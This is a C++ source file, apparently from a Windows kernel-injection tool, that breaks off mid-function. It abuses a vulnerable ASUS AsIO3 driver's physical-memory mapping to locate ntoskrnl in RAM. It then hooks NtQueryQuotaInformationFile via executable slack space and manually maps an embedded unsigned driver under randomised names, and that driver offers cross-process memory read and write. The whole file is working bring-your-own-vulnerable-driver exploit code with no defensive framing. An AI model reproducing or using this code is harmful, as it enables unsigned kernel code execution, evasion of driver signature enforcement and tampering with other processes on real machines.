
















#include "drvmap.hpp"
#include "sc_blob.hpp"

#include <windows.h>
#include <shellapi.h>
#include <cstdio>
#include <cstring>
#include <cwchar>
#include <string>
#include <vector>
#include <algorithm>

namespace rr {
namespace {

constexpr DWORD IOCTL_ASIO_MAP_PHYS   = 0xA040244C;
constexpr DWORD IOCTL_ASIO_UNMAP_PHYS = 0xA0402450;
constexpr DWORD RR_IOCTL_READ   = 0x00220000;
constexpr DWORD RR_IOCTL_WRITE  = 0x00220004;
constexpr DWORD RR_IOCTL_GETPEB = 0x00220008;

constexpr int RCDATA_RRK   = 120;
constexpr int RCDATA_ASIO3 = 121;
constexpr int RCDATA_ASUS  = 122;




constexpr uint32_t SLACK_LEN     = RRS_SC_SIZE;
constexpr uint32_t SCAN_PAGE_SIZE = 0x1000u;
constexpr size_t RR_NAME_MAX = 96;





constexpr wchar_t DEVICE_PLACEHOLDER[]  = L"\\Device\\RRDEVPLACEHOLDER";
constexpr wchar_t SYMLINK_PLACEHOLDER[] = L"\\GLOBAL??\\RRDEVSYMPLACEHOLDER";

std::wstring g_service_key;
std::wstring g_service_nt;
std::wstring g_device_short;
std::wstring g_device_name;

struct RrReq { uint32_t pid; uint32_t size; uint64_t addr; };

#pragma pack(push, 8)
struct AsioMapReq {
    uint64_t size;      
    uint64_t phys;      
    uint64_t hsection;  
    uint64_t va;        
    uint64_t obj;       
};
#pragma pack(pop)
static_assert(sizeof(AsioMapReq) == 0x28, "AsioMapReq");

struct UniStr { USHORT Length; USHORT MaximumLength; PWSTR Buffer; };
typedef LONG (NTAPI* PFN_NT_LOAD_DRIVER)(UniStr*);
typedef LONG (NTAPI* PFN_NT_UNLOAD_DRIVER)(UniStr*);
typedef LONG (NTAPI* PFN_NT_QUOTA)(HANDLE, void*, void*, ULONG, BOOLEAN, void*, ULONG, void*, BOOLEAN);



std::wstring hexw(unsigned long long v) {
    wchar_t b[32];
    std::swprintf(b, 32, L"0x%llX", v);
    return b;
}

bool load_rcdata(int id, const void*& data, size_t& size) {
    data = nullptr; size = 0;
    HRSRC info = FindResourceW(nullptr, MAKEINTRESOURCEW(id), RT_RCDATA);
    if (!info) return false;
    HGLOBAL h = LoadResource(nullptr, info);
    if (!h) return false;
    data = LockResource(h);
    size = SizeofResource(nullptr, info);
    return data != nullptr && size != 0;
}

bool read_file(const std::wstring& path, std::vector<uint8_t>& out) {
    out.clear();
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || sz.QuadPart > (256ll << 20)) {
        CloseHandle(h); return false;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != out.size()) { out.clear(); return false; }
    return true;
}

bool write_file(const std::wstring& path, const void* data, size_t size) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = size == 0 ? TRUE : WriteFile(h, data, static_cast<DWORD>(size), &put, nullptr);
    CloseHandle(h);
    return ok && put == size;
}

void append_file(const std::wstring& path, const std::wstring& text) {
    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ, nullptr, OPEN_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD put = 0;
    WriteFile(h, text.data(), static_cast<DWORD>(text.size() * sizeof(wchar_t)), &put, nullptr);
    CloseHandle(h);
}

bool is_elevated() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION el{};
    DWORD ret = 0;
    BOOL ok = GetTokenInformation(tok, TokenElevation, &el, sizeof(el), &ret);
    CloseHandle(tok);
    return ok && el.TokenIsElevated != 0;
}

bool enable_privilege(const wchar_t* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok)) return false;
    LUID luid{};
    if (!LookupPrivilegeValueW(nullptr, name, &luid)) { CloseHandle(tok); return false; }
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(tok, FALSE, &tp, 0, nullptr, nullptr);
    DWORD e = GetLastError();
    CloseHandle(tok);
    return ok && e == ERROR_SUCCESS;
}

bool random_bytes(void* dst, size_t len) {
    HMODULE adv = GetModuleHandleW(L"advapi32.dll");
    if (!adv) adv = LoadLibraryW(L"advapi32.dll");
    typedef BOOLEAN (WINAPI* PFN_RTLGENRANDOM)(PVOID, ULONG);
    PFN_RTLGENRANDOM gen = adv ? reinterpret_cast<PFN_RTLGENRANDOM>(GetProcAddress(adv, "SystemFunction036")) : nullptr;
    if (gen && gen(dst, static_cast<ULONG>(len))) return true;
    uint8_t* out = static_cast<uint8_t*>(dst);
    uint64_t s = GetTickCount64() ^ (static_cast<uint64_t>(GetCurrentProcessId()) << 32) ^
                 static_cast<uint64_t>(reinterpret_cast<uintptr_t>(&s));
    for (size_t i = 0; i < len; ++i) {
        s = s * 6364136223846793005ull + 1442695040888963407ull;
        out[i] = static_cast<uint8_t>(s >> 33);
    }
    return true;
}

std::wstring random_hex(size_t digits) {
    static const wchar_t* hx = L"0123456789ABCDEF";
    std::vector<uint8_t> b((digits + 1) / 2);
    random_bytes(b.data(), b.size());
    std::wstring out;
    out.reserve(digits);
    for (size_t i = 0; i < b.size() && out.size() < digits; ++i) {
        out.push_back(hx[b[i] >> 4]);
        if (out.size() < digits) out.push_back(hx[b[i] & 15]);
    }
    return out;
}

PFN_NT_LOAD_DRIVER ntdll_load_driver() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    return n ? reinterpret_cast<PFN_NT_LOAD_DRIVER>(GetProcAddress(n, "NtLoadDriver")) : nullptr;
}
PFN_NT_UNLOAD_DRIVER ntdll_unload_driver() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    return n ? reinterpret_cast<PFN_NT_UNLOAD_DRIVER>(GetProcAddress(n, "NtUnloadDriver")) : nullptr;
}



inline uint16_t rd16(const uint8_t* p) { uint16_t v; std::memcpy(&v, p, 2); return v; }
inline uint32_t rd32(const uint8_t* p) { uint32_t v; std::memcpy(&v, p, 4); return v; }
inline uint64_t rd64(const uint8_t* p) { uint64_t v; std::memcpy(&v, p, 8); return v; }

struct PeFile {
    const uint8_t* d = nullptr;
    size_t n = 0;
    uint32_t peOff = 0;
    uint32_t optOff = 0;
    uint16_t machine = 0;
    uint16_t numSec = 0;
    uint16_t optSize = 0;
    uint16_t optMagic = 0;
    uint32_t sizeOfImage = 0;
    uint32_t sizeOfHeaders = 0;
    uint32_t entryRva = 0;
    uint64_t imageBase = 0;

    bool parse(const uint8_t* data, size_t size) {
        d = data; n = size;
        if (n < 0x100 || rd16(d) != 0x5A4D) return false;
        peOff = rd32(d + 0x3C);
        if (static_cast<size_t>(peOff) + 0x18 > n || rd32(d + peOff) != 0x00004550) return false;
        machine = rd16(d + peOff + 4);
        numSec = rd16(d + peOff + 6);
        optSize = rd16(d + peOff + 20);
        optOff = peOff + 24;
        if (static_cast<size_t>(optOff) + optSize > n || optSize < 0x70) return false;
        optMagic = rd16(d + optOff);
        if (optMagic != 0x20B) return false; 
        entryRva = rd32(d + optOff + 16);
        imageBase = rd64(d + optOff + 24);
        sizeOfImage = rd32(d + optOff + 56);
        sizeOfHeaders = rd32(d + optOff + 60);
        return numSec > 0 && numSec < 96 && sizeOfImage != 0;
    }

    uint32_t rva2off(uint32_t rva) const {
        for (uint16_t i = 0; i < numSec; ++i) {
            const uint8_t* s = d + optOff + optSize + static_cast<size_t>(i) * 40;
            if (static_cast<size_t>(s - d) + 40 > n) break;
            uint32_t vsize = rd32(s + 8);
            uint32_t va = rd32(s + 12);
            uint32_t rsize = rd32(s + 16);
            uint32_t raw = rd32(s + 20);
            uint32_t span = std::max(vsize, rsize);
            if (rva >= va && rva < va + span) {
                if (rva - va >= rsize) return UINT32_MAX;
                uint32_t off = raw + (rva - va);
                return off < n ? off : UINT32_MAX;
            }
        }
        return UINT32_MAX;
    }

    uint32_t data_dir_rva(uint32_t idx) const {
        return rd32(d + optOff + 0x70 + idx * 8);
    }

    
    uint32_t export_rva(const char* name) const {
        if (!name) return 0;
        uint32_t expRva = data_dir_rva(0);
        if (!expRva) return 0;
        uint32_t o = rva2off(expRva);
        if (o == UINT32_MAX || static_cast<size_t>(o) + 0x28 > n) return 0;
        uint32_t numNames = rd32(d + o + 0x18);
        uint32_t funcs = rva2off(rd32(d + o + 0x1C));
        uint32_t names = rva2off(rd32(d + o + 0x20));
        uint32_t ords = rva2off(rd32(d + o + 0x24));
        if (funcs == UINT32_MAX || names == UINT32_MAX || ords == UINT32_MAX) return 0;
        for (uint32_t i = 0; i < numNames; ++i) {
            size_t no = names + static_cast<size_t>(i) * 4;
            size_t oo = ords + static_cast<size_t>(i) * 2;
            if (no + 4 > n || oo + 2 > n) return 0;
            uint32_t nameOff = rva2off(rd32(d + no));
            if (nameOff == UINT32_MAX || nameOff >= n) continue;
            const char* cand = reinterpret_cast<const char*>(d + nameOff);
            size_t left = n - nameOff;
            if (std::strncmp(cand, name, left) != 0) continue;
            uint16_t ord = rd16(d + oo);
            size_t fo = funcs + static_cast<size_t>(ord) * 4;
            if (fo + 4 > n) return 0;
            return rd32(d + fo);
        }
        return 0;
    }
};



struct SectionInfo { char name[9]; uint32_t va, vsize, rsize, raw, chars; };

bool section_info(const PeFile& pe, uint16_t i, SectionInfo& out) {
    if (i >= pe.numSec) return false;
    const uint8_t* s = pe.d + pe.optOff + pe.optSize + static_cast<size_t>(i) * 40;
    if (static_cast<size_t>(s + 40 - pe.d) > pe.n) return false;
    std::memset(&out, 0, sizeof(out));
    std::memcpy(out.name, s, 8);
    out.vsize = rd32(s + 8);
    out.va    = rd32(s + 12);
    out.rsize = rd32(s + 16);
    out.raw   = rd32(s + 20);
    out.chars = rd32(s + 36);
    return true;
}





uint32_t kernel_scan_rva(uint32_t rvaHook) {
    return rvaHook & ~(SCAN_PAGE_SIZE - 1);
}




bool find_slack_candidates(const PeFile& nt, const std::vector<uint8_t>& disk,
                           uint32_t rvaHook, std::vector<uint32_t>& out,
                           std::wstring& err) {
    out.clear();
    struct Run { uint32_t rva, len; int rank; };
    std::vector<Run> runs;
    for (uint16_t i = 0; i < nt.numSec; ++i) {
        SectionInfo s{};
        if (!section_info(nt, i, s)) continue;
        if (!(s.chars & 0x20000000u)) continue; 
        if (s.chars & 0x02000000u) continue;    
        if (s.chars & 0x80000000u) continue;    
        if (s.va < 0x10000u) continue;          
        if (!s.vsize && !s.rsize) continue;
        uint32_t span = std::max(s.vsize, s.rsize);
        if (span > (64u << 20)) continue;
        uint32_t endAddr = s.va + span;
        uint32_t pageEnd = (endAddr + SCAN_PAGE_SIZE - 1) & ~(SCAN_PAGE_SIZE - 1);
        if (pageEnd < s.va) continue;
        
        
        std::vector<uint8_t> image(pageEnd - s.va, 0);
        if (s.raw < nt.n) {
            size_t copy = std::min<size_t>(s.rsize, nt.n - s.raw);
            copy = std::min<size_t>(copy, image.size());
            std::memcpy(image.data(), disk.data() + s.raw, copy);
        }
        size_t i0 = 0, n = image.size();
        while (i0 < n) {
            if (image[i0] != 0) { ++i0; continue; }
            size_t j = i0;
            while (j < n && image[j] == 0) ++j;
            if (j - i0 >= SLACK_LEN) {
                const bool tail = (j == n);
                const bool rawBacked = (j <= s.rsize);
                const int rank = tail ? (rawBacked ? 0 : 1) : (rawBacked ? 2 : 3);
                runs.push_back({static_cast<uint32_t>(s.va + i0),
                                static_cast<uint32_t>(j - i0), rank});
            }
            i0 = j;
        }
    }
    if (runs.empty()) {
        err = L"no executable slack of " + std::to_wstring(SLACK_LEN) + L" bytes in kernel image";
        return false;
    }
    
    std::sort(runs.begin(), runs.end(), [](const Run& a, const Run& b) {
        if (a.rank != b.rank) return a.rank < b.rank;
        return a.len > b.len;
    });
    const int maxCandidates = 48;
    for (const auto& run : runs) {
        uint32_t first = (run.rva + 15u) & ~15u;
        uint32_t limit = run.rva + run.len;
        for (uint32_t cand = first; cand + SLACK_LEN <= limit; cand += 16u) {
            if (cand <= rvaHook + 5u) continue;
            if (((cand & 0xFFFu) + SLACK_LEN) > SCAN_PAGE_SIZE) continue;
            int32_t rel = static_cast<int32_t>(cand) - static_cast<int32_t>(rvaHook + 5u);
            if (rel <= 0) continue;
            if (std::find(out.begin(), out.end(), cand) == out.end()) out.push_back(cand);
            if (static_cast<int>(out.size()) >= maxCandidates) break;
        }
        if (static_cast<int>(out.size()) >= maxCandidates) break;
    }
    if (out.empty()) {
        err = L"executable slack found but none fits page/rel32 constraints";
        return false;
    }
    return true;
}



bool image_zero_in_section(const PeFile& nt, const std::vector<uint8_t>& disk,
                           uint32_t rva, uint32_t len) {
    if (rva + len < rva) return false;
    for (uint16_t i = 0; i < nt.numSec; ++i) {
        SectionInfo s{};
        if (!section_info(nt, i, s)) continue;
        uint32_t mapEnd = (s.va + s.vsize + SCAN_PAGE_SIZE - 1) & ~(SCAN_PAGE_SIZE - 1);
        if (mapEnd < s.va) continue;
        if (rva < s.va || rva + len > mapEnd) continue;
        for (uint32_t k = 0; k < len; ++k) {
            uint32_t off = rva + k - s.va;
            if (off < s.rsize && s.raw + off < disk.size() && disk[s.raw + off] != 0)
                return false;
        }
        return true;
    }
    return false;
}


bool flatten_pe(const PeFile& pe, std::vector<uint8_t>& flat) {
    flat.assign(pe.sizeOfImage, 0);
    size_t hdr = std::min<size_t>(pe.sizeOfHeaders, pe.n);
    if (hdr > flat.size()) hdr = flat.size();
    std::memcpy(flat.data(), pe.d, hdr);
    for (uint16_t i = 0; i < pe.numSec; ++i) {
        const uint8_t* s = pe.d + pe.optOff + pe.optSize + static_cast<size_t>(i) * 40;
        uint32_t vsize = rd32(s + 8);
        uint32_t va = rd32(s + 12);
        uint32_t rsize = rd32(s + 16);
        uint32_t raw = rd32(s + 20);
        if (!rsize || raw >= pe.n) continue;
        size_t copy = std::min<size_t>(std::min<uint32_t>(rsize, vsize ? vsize : rsize), pe.n - raw);
        if (va >= flat.size()) continue;
        copy = std::min<size_t>(copy, flat.size() - va);
        std::memcpy(flat.data() + va, pe.d + raw, copy);
    }
    return true;
}

size_t count_wide_literal(const std::vector<uint8_t>& flat, const wchar_t* lit) {
    const uint8_t* needle = reinterpret_cast<const uint8_t*>(lit);
    const size_t nbytes = (std::wcslen(lit) + 1) * sizeof(wchar_t);
    size_t hits = 0;
    for (size_t i = 0; i + nbytes <= flat.size(); ++i) {
        if (std::memcmp(flat.data() + i, needle, nbytes) == 0) { ++hits; i += nbytes - 1; }
    }
    return hits;
}

bool patch_driver_names(std::vector<uint8_t>& flat, const std::wstring& short_name, std::wstring& err) {
    if (short_name.empty() || short_name.size() > 60) { err = L"invalid device name"; return false; }
    const std::wstring dev = L"\\Device\\" + short_name;
    const std::wstring sym = L"\\GLOBAL??\\" + short_name;
    if (dev.size() >= RR_NAME_MAX || sym.size() >= RR_NAME_MAX) { err = L"device name too long"; return false; }
    struct Slot { const wchar_t* placeholder; const std::wstring* value; };
    const Slot slots[] = { {DEVICE_PLACEHOLDER, &dev}, {SYMLINK_PLACEHOLDER, &sym} };
    for (const auto& s : slots) {
        const uint8_t* needle = reinterpret_cast<const uint8_t*>(s.placeholder);
        const size_t nbytes = (std::wcslen(s.placeholder) + 1) * sizeof(wchar_t);
        size_t hits = 0, hit = 0;
        for (size_t i = 0; i + nbytes <= flat.size(); ++i) {
            if (std::memcmp(flat.data() + i, needle, nbytes) == 0) {
                ++hits; hit = i; i += nbytes - 1;
            }
        }
        if (hits != 1) { err = L"driver name placeholder not unique"; return false; }
        if (hit + RR_NAME_MAX * sizeof(wchar_t) > flat.size()) { err = L"driver name slot out of range"; return false; }
        std::memset(flat.data() + hit, 0, RR_NAME_MAX * sizeof(wchar_t));
        std::memcpy(flat.data() + hit, s.value->c_str(), (s.value->size() + 1) * sizeof(wchar_t));
    }
    return true;
}

struct IatFix { uint32_t iatRva; uint32_t exportRva; };

bool collect_imports(const PeFile& pe, const PeFile& nt, std::vector<IatFix>& out, std::wstring& err) {
    out.clear();
    uint32_t impRva = pe.data_dir_rva(1);
    if (!impRva) return true;
    uint32_t o = pe.rva2off(impRva);
    if (o == UINT32_MAX) { err = L"import directory out of range"; return false; }
    for (uint32_t i = 0; i < 64; ++i) {
        size_t off = o + static_cast<size_t>(i) * 20;
        if (off + 20 > pe.n) break;
        uint32_t oft = rd32(pe.d + off + 0);
        uint32_t ft = rd32(pe.d + off + 16);
        if (!oft && !ft) break;
        if (!ft) continue;
        uint32_t srcThunk = oft ? oft : ft;
        for (uint32_t k = 0; k < 256; ++k) {
            uint32_t thunkOff = pe.rva2off(srcThunk + k * 8);
            if (thunkOff == UINT32_MAX || thunkOff + 8 > pe.n) break;
            uint64_t val = rd64(pe.d + thunkOff);
            if (!val) break;
            if (val & (1ull << 63)) { err = L"ordinal import not supported"; return false; }
            uint32_t nameRva = static_cast<uint32_t>(val & 0x7FFFFFFFull);
            uint32_t nameOff = pe.rva2off(nameRva);
            if (nameOff == UINT32_MAX || nameOff + 2 >= pe.n) { err = L"bad import name"; return false; }
            const char* fname = reinterpret_cast<const char*>(pe.d + nameOff + 2);
            if (static_cast<size_t>(nameOff + 2) >= pe.n) { err = L"bad import name"; return false; }
            uint32_t exp = nt.export_rva(fname);
            if (!exp) {
                std::string nm(fname);
                err = L"ntoskrnl export not found: ";
                for (char c : nm) err.push_back(static_cast<wchar_t>(static_cast<unsigned char>(c)));
                return false;
            }
            IatFix f{ ft + k * 8, exp };
            out.push_back(f);
        }
    }
    return true;
}



bool map_phys(HANDLE dev, uint64_t phys, uint64_t size, AsioMapReq& out) {
    out = {};
    AsioMapReq req{};
    req.size = size;
    req.phys = phys;
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(dev, IOCTL_ASIO_MAP_PHYS, &req, sizeof(req), &out, sizeof(out), &ret, nullptr);
    if (!ok) { out = {}; return false; }
    return ret == sizeof(out) && out.va != 0;
}

void unmap_phys(HANDLE dev, AsioMapReq& m) {
    if (!m.va) return;
    DWORD ret = 0;
    DeviceIoControl(dev, IOCTL_ASIO_UNMAP_PHYS, &m, sizeof(m), nullptr, 0, &ret, nullptr);
    m.va = 0;
}





constexpr uint64_t PHYS_GRAN = 0x10000ull;
bool map_phys_view(HANDLE dev, uint64_t phys, uint64_t size, AsioMapReq& out, uint64_t& bias) {
    bias = 0;
    out = {};
    if (!size || size > (64ull << 20)) return false;
    uint64_t base = phys & ~(PHYS_GRAN - 1);
    uint64_t off = phys - base;
    uint64_t len = (size + off + PHYS_GRAN - 1) & ~(PHYS_GRAN - 1);
    if (!map_phys(dev, base, len, out)) return false;
    bias = off;
    return true;
}

bool is_user_view(uint64_t va) {
    if (va < 0x10000 || va >= 0x00007FFFFFFFFFFFULL) return false;
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(reinterpret_cast<LPCVOID>(static_cast<uintptr_t>(va)), &mbi, sizeof(mbi)) != sizeof(mbi))
        return false;
    if (mbi.State != MEM_COMMIT) return false;
    DWORD p = mbi.Protect & 0xFF;
    return p == PAGE_READWRITE || p == PAGE_EXECUTE_READWRITE || p == PAGE_WRITECOPY ||
           p == PAGE_EXECUTE_WRITECOPY || p == PAGE_READONLY;
}

bool page_equal(const uint8_t* mem, const uint8_t* disk, size_t len, const std::vector<uint8_t>& mask) {
    if (mask.size() != len) return std::memcmp(mem, disk, len) == 0;
    for (size_t i = 0; i < len; ++i)
        if (!mask[i] && mem[i] != disk[i]) return false;
    return true;
}



std::wstring g_worker_status_path;
std::wstring g_worker_log;

void wlog(const std::wstring& line) {
    g_worker_log += line;
    g_worker_log += L"\n";
    write_file(g_worker_status_path, g_worker_log.data(), g_worker_log.size() * sizeof(wchar_t));
}

struct KernelScan {
    uint64_t physRva0 = 0;
};

bool scan_kernel(HANDLE dev, const PeFile& nt, const std::vector<uint8_t>& ntDisk,
                 uint32_t rvaScan, uint32_t rvaHook, const uint8_t* hookBytes,
                 std::vector<uint8_t>& relocMask, KernelScan& out, std::wstring& err) {
    uint32_t pageOff = nt.rva2off(rvaScan);
    uint32_t hookOff = nt.rva2off(rvaHook);
    if (pageOff == UINT32_MAX || pageOff + 0x1000 > ntDisk.size() || hookOff == UINT32_MAX || hookOff + 5 > ntDisk.size()) {
        err = L"ntoskrnl disk image does not cover scan/hook pages";
        return false;
    }
    std::vector<uint8_t> diskPage(ntDisk.begin() + pageOff, ntDisk.begin() + pageOff + 0x1000);

    
    
    relocMask.clear();
    uint32_t relRva = nt.data_dir_rva(5);
    uint32_t relOff = relRva ? nt.rva2off(relRva) : UINT32_MAX;
    bool anyReloc = false;
    if (relOff != UINT32_MAX) {
        size_t limit = std::min<size_t>(ntDisk.size(), static_cast<size_t>(relOff) + 0x100000);
        size_t o = relOff;
        while (o + 8 <= limit) {
            uint32_t page = rd32(ntDisk.data() + o);
            uint32_t sz = rd32(ntDisk.data() + o + 4);
            if (!page || sz < 8 || o + sz > limit) break;
            size_t cnt = (sz - 8) / 2;
            for (size_t k = 0; k < cnt && o + 8 + k * 2 + 2 <= limit; ++k) {
                uint16_t e = rd16(ntDisk.data() + o + 8 + k * 2);
                if ((e >> 12) != 10) continue;
                uint32_t r = page + (e & 0xFFF);
                if (r >= rvaScan && r + 4 <= rvaScan + 0x1000) {
                    if (relocMask.size() != 0x1000) relocMask.assign(0x1000, 0);
                    for (uint32_t b = 0; b < 4; ++b) relocMask[r - rvaScan + b] = 1;
                    anyReloc = true;
                }
            }
            o += sz;
        }
    }
    if (!anyReloc) relocMask.clear();

    uint64_t totalKB = 0;
    if (!GetPhysicallyInstalledSystemMemory(&totalKB) || !totalKB) totalKB = 16ull * 1024 * 1024;
    uint64_t total = totalKB * 1024ull;
    total = std::min<uint64_t>(total + (64ull << 20), 64ull << 30);

    auto validate = [&](uint64_t physPage) -> bool {
        if (physPage < rvaScan) return false;
        uint64_t base = physPage - rvaScan;
        uint64_t hookPage = base + (rvaHook & ~0xFFFu);
        AsioMapReq m{};
        uint64_t bias = 0;
        if (!map_phys_view(dev, hookPage, 0x1000, m, bias)) return false;
        bool ok = false;
        if (is_user_view(m.va)) {
            const uint8_t* p = reinterpret_cast<const uint8_t*>(static_cast<uintptr_t>(m.va + bias));
            uint32_t off = rvaHook & 0xFFF;
            ok = off + 5 <= 0x1000 && std::memcmp(p + off, hookBytes, 5) == 0;
        }
        unmap_phys(dev, m);
        return ok;
    };

    const uint64_t BLOCK = 64ull << 20;
    bool sawUser = false, sawAny = false;
    auto pass = [&](uint64_t step) -> bool {
        for (uint64_t phys = 0; phys < total;) {
            uint64_t want = std::min(BLOCK, total - phys) & ~(PHYS_GRAN - 1);
            if (!want) break;
            AsioMapReq m{};
            uint64_t used = want;
            if (!map_phys(dev, phys, used, m)) {
                used = 2ull << 20;
                if (!map_phys(dev, phys, used, m)) { phys += used; continue; }
            }
            sawAny = true;
            if (is_user_view(m.va)) {
                sawUser = true;
                const uint8_t* p = reinterpret_cast<const uint8_t*>(static_cast<uintptr_t>(m.va));
                for (uint64_t off = 0; off + 0x1000 <= used; off += step) {
                    if (p[off] != diskPage[0]) continue;
                    if (!page_equal(p + off, diskPage.data(), 0x1000, relocMask)) continue;
                    uint64_t physPage = phys + off;
                    if (validate(physPage)) {
                        out.physRva0 = physPage - rvaScan;
                        unmap_phys(dev, m);
                        return true;
                    }
                }
            }
            unmap_phys(dev, m);
            phys += used;
        }
        return false;
    };

    if (pass(1ull << 21)) return true;   
    wlog(L"phys: coarse scan miss, running 4K scan");
    if (pass(0x1000u)) return true;
    err = L"ntoskrnl image not found in physical memory";
    if (!sawAny) err += L" (no phys map succeeded)";
    else if (!sawUser) err += L" (mapped view is not user accessible)";
    return false;
}

bool test_rrbus(const std::wstring& shortName, std::wstring& err) {
    const std::wstring path = L"\\\\.\\" + shortName;
    HANDLE d = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL, nullptr);
    if (d == INVALID_HANDLE_VALUE) {
        err = L"CreateFile(" + path + L") failed: " + hexw(GetLastError());
        return false;
    }
    bool ok = false;
    uint64_t probe = 0x1122334455667788ull, got = 0;
    DWORD ret = 0;
    RrReq req{ GetCurrentProcessId(), 8, reinterpret_cast<uint64_t>(&probe) };
    if (DeviceIoControl(d, RR_IOCTL_READ, &req, sizeof(req), &got, sizeof(got), &ret, nullptr) &&
        ret == sizeof(got) && got == probe) {
        uint64_t peb = 0;
        uint32_t pid = GetCurrentProcessId();
        if (DeviceIoControl(d, RR_IOCTL_GETPEB, &pid, sizeof(pid), &peb, sizeof(peb), &ret, nullptr) &&
            ret == sizeof(peb) && peb != 0) {
            ok = true;
        } else {
            err = L"device GET_PEB failed: " + hexw(GetLastError());
        }
    } else {
        err = L"device READ self test failed: " + hexw(GetLastError());
    }
    CloseHandle(d);
    return ok;
}

bool inject_kernel(HANDLE dev, const void* rrkData, size_t rrkSize, const std::wstring& shortName, std::wstring& err) {
    wchar_t sysdir[MAX_PATH]{};
    if (!GetSystemDirectoryW(sysdir, MAX_PATH)) { err = L"GetSystemDirectory failed"; return false; }
    std::wstring ntPath = std::wstring(sysdir) + L"\\ntoskrnl.exe";
    std::vector<uint8_t> ntDisk;
    if (!read_file(ntPath, ntDisk)) { err = L"cannot read " + ntPath; return false; }
    PeFile nt;
    if (!nt.parse(ntDisk.data(), ntDisk.size())) { err = L"bad ntoskrnl PE"; return false; }

    const uint32_t rvaHook = nt.export_rva("NtQueryQuotaInformationFile");
    uint32_t rvaAlloc = nt.export_rva("ExAllocatePool2");
    uint32_t allocFlags = 0x80u; 
    if (!rvaAlloc) {
        
        
        
        rvaAlloc = nt.export_rva("ExAllocatePoolWithTag");
        allocFlags = 0u;
    }
    const uint32_t rvaIocDev = nt.export_rva("IoCreateDriver");
    const uint32_t rvaCurProc = nt.export_rva("PsGetCurrentProcess");
    const uint32_t rvaMmCopy = nt.export_rva("MmCopyVirtualMemory");
    if (!rvaHook || !rvaAlloc || !rvaIocDev || !rvaCurProc || !rvaMmCopy) {
        err = L"required ntoskrnl export missing";
        return false;
    }

    std::vector<uint32_t> slackList;
    std::wstring slackErr;
    if (!find_slack_candidates(nt, ntDisk, rvaHook, slackList, slackErr)) {
        err = slackErr;
        return false;
    }
    wlog(L"slack candidates=" + std::to_wstring(slackList.size()) + L" first=" + hexw(slackList[0]));

    uint32_t hookOff = nt.rva2off(rvaHook);
    if (hookOff == UINT32_MAX || hookOff + 5 > ntDisk.size()) { err = L"hook RVA outside image"; return false; }
    uint8_t hookBytes[5];
    std::memcpy(hookBytes, ntDisk.data() + hookOff, 5);

    
    PeFile rrkPe;
    if (!rrkPe.parse(reinterpret_cast<const uint8_t*>(rrkData), rrkSize)) { err = L"bad rrk.sys PE"; return false; }
    if (rrkPe.sizeOfImage > (1u << 20) || rrkPe.entryRva >= rrkPe.sizeOfImage) { err = L"unexpected rrk.sys layout"; return false; }
    std::vector<uint8_t> flat;
    flatten_pe(rrkPe, flat);
    if (!patch_driver_names(flat, shortName, err)) return false;
    std::vector<IatFix> fixups;
    std::wstring ierr;
    if (!collect_imports(rrkPe, nt, fixups, ierr)) { err = L"rrk imports: " + ierr; return false; }
    if (fixups.empty() || fixups.size() > 64) { err = L"unexpected rrk import count"; return false; }

    uint32_t payloadSize = rrkPe.sizeOfImage + 8 + static_cast<uint32_t>(fixups.size()) * 8;
    uint8_t* payload = static_cast<uint8_t*>(VirtualAlloc(nullptr, payloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!payload) { err = L"VirtualAlloc payload failed"; return false; }
    std::memcpy(payload, flat.data(), flat.size());
    {
        uint8_t* meta = payload + rrkPe.sizeOfImage;
        uint32_t count = static_cast<uint32_t>(fixups.size());
        std::memcpy(meta, &count, 4);
        uint32_t zero = 0;
        std::memcpy(meta + 4, &zero, 4);
        for (size_t i = 0; i < fixups.size(); ++i) {
            std::memcpy(meta + 8 + i * 8, &fixups[i].iatRva, 4);
            std::memcpy(meta + 8 + i * 8 + 4, &fixups[i].exportRva, 4);
        }
    }

    
    const uint32_t rvaScan = kernel_scan_rva(rvaHook);
    std::vector<uint8_t> relocMask;
    KernelScan ks;
    std::wstring serr;
    if (!scan_kernel(dev, nt, ntDisk, rvaScan, rvaHook, hookBytes, relocMask, ks, serr)) {
        VirtualFree(payload, 0, MEM_RELEASE);
        err = serr;
        return false;
    }
    wlog(L"kernel phys rva0=" + hexw(ks.physRva0));

    bool ok = false;
    err.clear();
    AsioMapReq mHook{}, mSlack{};
    const uint64_t physHookPage = ks.physRva0 + (rvaHook & ~0xFFFu);
    uint64_t biasHook = 0;
    if (!map_phys_view(dev, physHookPage, 0x1000, mHook, biasHook) || !is_user_view(mHook.va)) {
        err = L"cannot map hook page";
        goto done;
    }
    {
        uint8_t* hp = reinterpret_cast<uint8_t*>(static_cast<uintptr_t>(mHook.va + biasHook));
